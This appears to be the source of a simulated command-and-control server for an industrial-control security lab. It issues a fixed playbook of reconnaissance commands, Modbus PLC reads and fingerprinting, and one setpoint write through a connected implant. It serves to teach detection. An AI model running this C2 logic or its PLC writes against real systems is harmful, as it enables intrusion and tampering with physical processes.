"""
Scenario: SIMULATED command-and-control for the initial-access exercise.

TEACHING ARTIFACT. This represents an attacker-controlled host that an
engineering workstation beacons back to after an operator runs a
"ClickFix"-style pasted command (see docs/EXERCISES.md, module 4.6).

When the lab implant (apps/workstation/lab-foothold) connects, this C2 runs a
short, fixed playbook over the session:

  1. local reconnaissance on the workstation,
  2. a pivot into the OT network - reading the PLC and trying the remote I/O,
     fingerprinting the PLC, and one engineering write - all over the
     workstation's own, legitimate Modbus path. That last part is the point:
     the firewall and the IP allowlist cannot help, because the workstation is
     authorised. Only behaviour (baseline, the Modbus matrix, program/restart
     events) gives it away.

It is intentionally simple and NOT stealthy: plain text, a fixed playbook, no
encryption or evasion. It only talks to the lab implant, on the lab network.
The single write re-writes a setpoint with its CURRENT value, so the process
is not disturbed - the lesson is that the write is detected regardless.

Started by:  ./labctl.sh scenario foothold
Stopped by:  ./labctl.sh scenario stop
"""

from __future__ import annotations

import socket
import time

from ..common import env_int, setup_logging

log = setup_logging("attacker-c2")

# A one-liner that runs on the workstation through the implant. It uses the
# lab's own Modbus client (already on the workstation image, PYTHONPATH=/opt/otlab).
_PY = 'python3 -c \'import sys; sys.path.insert(0, "/opt/otlab"); {body}\''


def _py(body: str) -> str:
    return _PY.format(body=body)


PLAYBOOK: list[tuple[str, str]] = [
    ("who and where am I?", "id; hostname"),
    ("local addresses", "ip -o -4 addr show scope global"),
    ("how do I reach the OT network?", "ip route"),
    ("read the PLC over the workstation's Modbus path", "plc-tags --host 10.10.1.10"),
    ("try the remote I/O module directly (should the firewall allow this?)",
     "plc-tags --host 10.10.1.20 --fio"),
    ("fingerprint the PLC (Modbus device identification)",
     _py('from otlab.modbus import ModbusClient; '
         'print(ModbusClient("10.10.1.10", 502, timeout=3).read_device_identification(2))')),
    ("engineering write to a PLC setpoint (value unchanged - demonstration only)",
     _py('from otlab.modbus import ModbusClient; from otlab import tags as T; '
         'c = ModbusClient("10.10.1.10", 502, timeout=3); '
         'v = c.read_holding_registers(T.HR_SP_PUMP_START, 1)[0]; '
         'c.write_register(T.HR_SP_PUMP_START, v); '
         'print("wrote PumpStart =", v / 100, "%")')),
]


def _recv_output(conn: socket.socket, quiet: float = 1.5, hard: float = 30.0) -> str:
    """Collect output until the implant goes quiet for `quiet` seconds."""
    conn.settimeout(quiet)
    start = time.monotonic()
    chunks: list[bytes] = []
    while time.monotonic() - start < hard:
        try:
            data = conn.recv(4096)
        except socket.timeout:
            break
        if not data:          # implant closed the connection
            break
        chunks.append(data)
    return b"".join(chunks).decode(errors="replace").rstrip()


def _run_session(conn: socket.socket, addr) -> None:
    log.warning("implant connected from %s:%d", addr[0], addr[1])
    hello = _recv_output(conn, quiet=1.0)
    if hello:
        log.info("implant: %s", hello.strip())
    for desc, cmd in PLAYBOOK:
        log.warning(">>> %s", desc)
        log.info("    $ %s", cmd)
        conn.sendall((cmd + "\n").encode())
        for line in _recv_output(conn).splitlines():
            log.info("    | %s", line)
        time.sleep(2)
    log.warning("playbook complete - holding the session open (a real operator would keep typing)")
    conn.settimeout(None)
    while conn.recv(4096):      # idle until the implant disconnects
        pass


def main() -> None:
    port = env_int("C2_PORT", 4444)
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(1)
    log.warning("SIMULATED C2 listening on 0.0.0.0:%d - waiting for the workstation to call back", port)
    while True:
        conn, addr = srv.accept()
        try:
            _run_session(conn, addr)
        except OSError as exc:
            log.warning("session ended: %s", exc)
        finally:
            conn.close()
            log.warning("implant disconnected")


if __name__ == "__main__":
    main()
